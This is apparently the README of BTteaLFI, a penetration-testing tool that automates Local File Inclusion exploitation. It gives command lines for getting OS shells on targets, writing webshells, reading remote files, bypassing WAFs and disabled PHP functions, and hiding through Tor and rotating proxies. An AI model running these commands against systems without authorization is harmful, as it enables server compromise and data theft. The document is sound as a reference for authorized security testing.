
This project is licensed under the [GNU General Public License v2.0 (GPLv2)](LICENSE.txt).

Current version: `v3.0#beta.20`. For the changelog, please see [ChangeLog.md](ChangeLog.md).

## Disclaimer

This tool is intended for authorized security testing and research purposes only. Unauthorized use of this tool against targets is illegal. Users are solely responsible for compliance with all applicable laws.


<div align="center">

# BTteaLFI

![BTteaLFI](data/img/logo.png)

**Automated LFI vulnerability detection and exploitation tool — built for penetration testers**

[![Python 3.x](https://img.shields.io/badge/python-3.x-blue.svg)](https://www.python.org/)
[![License: GPLv2](https://img.shields.io/badge/license-GPLv2-red.svg)](LICENSE.txt)
[![Version](https://img.shields.io/badge/version-v3.0%23beta.20-green.svg)](ChangeLog.md)

**English** | [繁體中文](README-zh-TW.md)

</div>

---


BTteaLFI is an open-source penetration testing tool that automatically detects and exploits Local File Inclusion (LFI) vulnerabilities. With a sqlmap-like interface, it supports 12 detection techniques, covering everything from basic file reading to Remote Code Execution (RCE).

Pure Python implementation, **zero external dependencies** — just clone and run.



## Screenshot
![Full scan](data/img/readfile.png)


## Features

| Category | Description |
|----------|-------------|
| **12 Detection Techniques** | Absolute Path (AP), Relative Path (RP), php://filter (PHP_F), Suffix Truncation (ST), Wrapper (WRAP), RFI, SSRF, Race Condition (RC), Session Upload Progress (SUP), pearcmd.php (PEAR), PHP CGI (CGI), Gopherus (GOP) |
| **Interactive OS Shell** | 7 RCE methods, including CVE-2024-2961 glibc iconv heap exploitation (automatic libc download, memory layout scanning, three-tier attack strategy) |
| **CVE-2024-4577** | PHP CGI argument injection (`%AD` soft hyphen bypass), supports file reading and RCE on Windows |
| **Interactive LFI Shell** | Quickly browse the target file system, with php://filter base64 auto-decoding and `--dump` for local download |
| **Proxy & Anonymity** | HTTP/SOCKS4/SOCKS5 proxy, proxy rotation, Tor anonymity network, Burp Suite compatible |
| **Burp Suite Integration** | Load raw HTTP request files (`-r`), proxy mode auto-increases timeout |
| **Tamper Scripts** | Custom WAF bypass rules with multi-script chaining |
| **Session Management** | Automatically saves scan results to avoid redundant testing |
| **Zero Dependencies** | Pure Python stdlib implementation, no `pip install` required |

## Installation

Requires only Python 3.x. No additional packages needed.

```bash
git clone https://github.com/BTtea/BTteaLFI.git
cd BTteaLFI
python bttealfi.py -h
```

## Demo

### Full Scan — Automatically detect available techniques
![Full scan](data/img/readfile.png)

### Interactive LFI Shell
![lfi-shell](data/img/lfi-shell.png)

### CVE-2024-2961 — glibc iconv heap overflow to OS Shell
![CVE-2024-2961 os-shell](data/img/readfile_2_os-shell(cve-2024-2961).png)

### CVE-2024-4577 — PHP CGI argument injection to OS Shell (Windows)
![CVE-2024-4577 os-shell](data/img/CVE-2024-4577.png)


## Quick Start

```bash
# Basic scan
python bttealfi.py -u "http://target/vuln.php?page=" --batch

# POST parameter
python bttealfi.py -u "http://target/vuln.php" --data "page=" --batch

# JSON parameter
python bttealfi.py -u "http://target/vuln.php" --data '{"page":""}' --batch

# Basic scan (mark injection point with *)
python bttealfi.py -u "http://target/vuln.php?page=*" --batch

# Load Burp Suite raw request file
python bttealfi.py -r request.txt --batch

# Get interactive OS Shell (auto-selects best RCE method)
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --batch

# Interactive LFI Shell (quickly read target files)
python bttealfi.py -u "http://target/vuln.php?page=" --lfi-shell --batch
```

## Usage

<details>
<summary>Full parameter list</summary>

```
$ python bttealfi.py -h

     / ┳┓┏┳┓     ┓ ┏┓┳  v3.0#beta.20
    /  ┣┫ ┃ ╋┏┓┏┓┃ ┣ ┃
 . /   ┻┛ ┻ ┗┗ ┗┻┗┛┻ ┻  https://github.com/BTtea/BTteaLFI

options:
  -h, --help            show this help message and exit
  --technique TECHNIQUE
                        Specify testing techniques: AP, RP, PHP_F, ST, WRAP, RFI, SSRF, GOP, RC, SUP, PEAR, CGI
  --skip-technique SKIP_TECHNIQUE
                        Skip specified testing techniques (e.g. --skip-technique AP,ST)
  -p PARAM              Specify parameters
  --skip PARAM          skip parameters

Target:
  -u, --url URL         input URL
  -r REQUESTFILE        Load HTTP request from a file (e.g. saved from Burp Suite)
  --data DATA           POST data
  --force-ssl           Force usage of SSL/HTTPS for requests (useful with -r)

General:
  --version             Show program's version number and exits
  -v DEBUG_LEVEL        debug information

Request:
  --method METHOD       Method
  --cookie COOKIE       cookie session
  -H, --header HEADER   headers
  --random-agent        Use randomly selected HTTP User-Agent header value
  --tamper TAMPER       tamper file
  --timeout Number      Time to wait for the web page response, default is 5 seconds (30 when using proxy)
  --retries Number      Number of retries on connection failure, default is 5
  --proxy PROXY         Use a proxy (e.g. --proxy "http://127.0.0.1:8080" or --proxy "socks5://127.0.0.1:9050")
  --proxy-cred PROXY_CRED
                        Proxy authentication credentials (username:password)
  --proxy-file PROXY_FILE
                        Load proxy list from file for round-robin rotation
  --tor                 Use Tor anonymity network (default: SOCKS5 127.0.0.1:9050)
  --tor-port TOR_PORT   Set Tor proxy port (default: 9050)
  --tor-type {SOCKS4,SOCKS5,HTTP}
                        Set Tor proxy type (default: SOCKS5)
  --check-tor           Check that Tor is used properly

Testing:
  --prefix PREFIX       Specify prefix
  --suffix SUFFIX       Specify suffix
  --php-wrap PHP_WRAP   Default test keywords for 'php://filter'
  --suffix-ext SUFFIX_EXT
                        Forced file extension appended by include() (e.g. --suffix-ext .php)
  --rc-count RC_COUNT   Max race condition attempts for RC/SUP techniques. Default: 500
  --tmp-dir TMP_DIR     Custom temp directory for RC/SUP webshell placement (e.g. --tmp-dir /tmp or --tmp-dir C:/xampp/tmp)
  --level {1,2,3}       File type detection level. Default: 1
  --backend-app {all,php,aspx,jsp}
                        Web backend technology (php, aspx, jsp). Default: all.
  --os-shell            Prompt for an interactive OS command shell via RCE
  --web-root WEB_ROOT   Web document root path for webshell upload (e.g. /var/www/html). Auto-detected if omitted
  --direct-pwn          Skip webshell upload and use direct command execution mode (CVE-2024-2961)
  --lfi-shell           Prompt for an interactive LFI shell
  --move Number         Number of path traversal levels, default is 8
  --path-depth Number   Traversal range for testing LFI path depth, default is 0
  --st-range MAX-MIN    Suffix truncation test range (e.g. 4096-3900). Default: 4096-4000 for Linux, 256-100 for Windows
  --phpinfo URL         URL of a phpinfo() page on the target for race condition attacks (e.g. http://target/info.php)
  --phpinfo-req FILE    Load raw HTTP request file for phpinfo (Burp Suite style). Use when phpinfo requires POST parameters or custom headers
  --callback-host HOST  Your IP/hostname reachable from the target for out-of-band SSRF detection (e.g. 192.168.1.100)
  --callback-port PORT  Fixed port for the SSRF callback listener. Default: random port in 49152-65535
  --callback-timeout SECONDS
                        Seconds to wait for RFI/SSRF callback. Default: 5
  --skip-xss            Skip XSS payload testing
  --test-skip Prompt    Skip payload tests for the specified prompt.

Detection:
  --detect-prefix DETECT_PREFIX
                        Context prefix for LFI file output
  --detect-suffix DETECT_SUFFIX
                        Context suffix for LFI file output
  --dump                Convert text output into a download

Output / Session:
  --batch               Never ask for user input, use the default behavior
  --answer ANSWER       Set predefined answers (e.g. "quit=N,follow=N")
  --flush-session       Flush all session files for current domain
  --flush-current-session
                        Flush the session file for the current URL path and parameters only
  --fresh-queries       Run scan without loading or saving session data

Miscellaneous:
  --os OS type          Specify the backend operating system
```

</details>

#### Specifying Techniques

```bash
# Test only specific techniques
python bttealfi.py -u "http://target/vuln.php?page=" --technique RFI,SSRF --callback-host 192.168.1.100 --batch

# Skip specific techniques (mutually exclusive with --technique)
python bttealfi.py -u "http://target/vuln.php?page=" --skip-technique AP,ST --batch

# Custom suffix truncation range
python bttealfi.py -u "http://target/vuln.php?page=" --technique ST --st-range 4096-3900 --batch

# PHP CGI argument injection (CVE-2012-1823 / CVE-2024-4577)
python bttealfi.py -u "http://target/vuln.php?page=" --technique CGI --batch
```

#### RCE & OS Shell

```bash
# Auto-select best RCE method for OS Shell
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --batch

# Specify webshell upload directory
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --web-root /var/www/html --batch

# Skip webshell upload, use CVE-2024-2961 direct command execution
python bttealfi.py -u "http://target/vuln.php?page=" --os-shell --direct-pwn --batch

# Race condition attack (requires phpinfo page)
python bttealfi.py -u "http://target/vuln.php?page=" --phpinfo http://target/phpinfo.php --technique AP,RP,RC,SUP --batch
```

#### LFI Shell

```bash
# Interactive LFI Shell
python bttealfi.py -u "http://target/vuln.php?page=" --lfi-shell --batch

# With content filtering and local download
python bttealfi.py -u "http://target/vuln.php?page=" --lfi-shell --detect-prefix "prefix" --detect-suffix "suffix" --dump --batch
```

#### Proxy & Anonymity

```bash
# HTTP proxy (Burp Suite compatible)
python bttealfi.py -u "http://target/vuln.php?page=" --proxy "http://127.0.0.1:8080" --batch

# Proxy authentication
python bttealfi.py -u "http://target/vuln.php?page=" --proxy "http://127.0.0.1:8080" --proxy-cred "user:pass" --batch

# Proxy rotation
python bttealfi.py -u "http://target/vuln.php?page=" --proxy-file proxies.txt --batch

# SOCKS5 proxy
python bttealfi.py -u "http://target/vuln.php?page=" --proxy "socks5://127.0.0.1:9050" --batch

# Tor anonymity network
python bttealfi.py -u "http://target/vuln.php?page=" --tor --check-tor --batch
```

#### Session Management

```bash
# Flush all sessions for the domain
python bttealfi.py -u "http://target/vuln.php?page=" --flush-session --batch

# Flush session for current URL only
python bttealfi.py -u "http://target/vuln.php?page=" --flush-current-session --batch

# Run without loading or saving session data (like sqlmap's --fresh-queries)
python bttealfi.py -u "http://target/vuln.php?page=" --fresh-queries --batch
```

## Supported Techniques

| Code | Technique | Description |
|------|-----------|-------------|
| AP | Absolute Path | Direct absolute path access |
| RP | Relative Path | `../` path traversal |
| PHP_F | php://filter | Read source code via PHP filter wrapper (base64 auto-decode) |
| ST | Suffix Truncation | Exploit OS path length limits to truncate appended suffix (Linux 4096 / Windows 256) |
| WRAP | Wrapper Detection | Detect `data://`, `expect://`, `input://` and other PHP wrappers |
| RFI | Remote File Inclusion | Remote file inclusion (Out-of-Band callback detection) |
| SSRF | Server-Side Request Forgery | Server-side request forgery detection |
| RC | Race Condition | phpinfo() race condition exploitation (requires `--phpinfo`) |
| SUP | Session Upload Progress | PHP Session Upload Progress race condition |
| PEAR | pearcmd.php | Exploit PEAR installer to write webshell |
| CGI | PHP CGI Injection | CVE-2012-1823 / CVE-2024-4577 argument injection |
| GOP | Gopherus | gopher:// protocol exploitation |

## OS Shell RCE Methods

When an exploitable vulnerability is detected, `--os-shell` attempts the following RCE methods in order:

1. **data:// wrapper** — Direct PHP code execution
2. **php://filter + CVE-2024-2961** — glibc iconv heap overflow, no outbound connection needed
3. **php://input** — POST body injection
4. **phpinfo() Race Condition** — Race condition to write temp file
5. **Session Upload Progress** — PHP session race condition
6. **pearcmd.php** — PEAR installer webshell write
7. **CVE-2024-4577 / CVE-2012-1823** — PHP CGI argument injection

Supports `disable_functions` bypass: when `system()` is disabled, automatically tries `passthru()`, `exec()`, `shell_exec()`, `popen()`, `proc_open()` and other alternative functions.


## Notes

sqlmap is truly a perfect and outstanding tool that makes my penetration testing work convenient and fast. However, there wasn't a fully automated tool for LFI that I found really practical. I also grew tired of having to redesign exploitation scripts every time I discovered an LFI vulnerability. Therefore, I developed this project based on my own experience and by referencing sqlmap's operational mechanisms. Every time I complete a feature, I increasingly appreciate how truly powerful and outstanding sqlmap is.

~~That said, this project has not fully met my expectations. There are many advanced features I want to implement but haven't yet, mostly due to my limited programming experience, which makes maintaining the code difficult. In fact, I was preparing for a fourth refactoring of this project 😉~~

Since 2026/12/08, Claude Opus 4.6 has been assisting with maintenance, and the project's maintenance and development have made tremendous progress.

## Acknowledgments

- [onefiresticks](https://github.com/onefiresticks) — Code architecture design guidance
- [fzwww](https://github.com/fzwww) — Source code optimization
- [r888800009](https://github.com/r888800009) — Fourth refactoring modularization advice
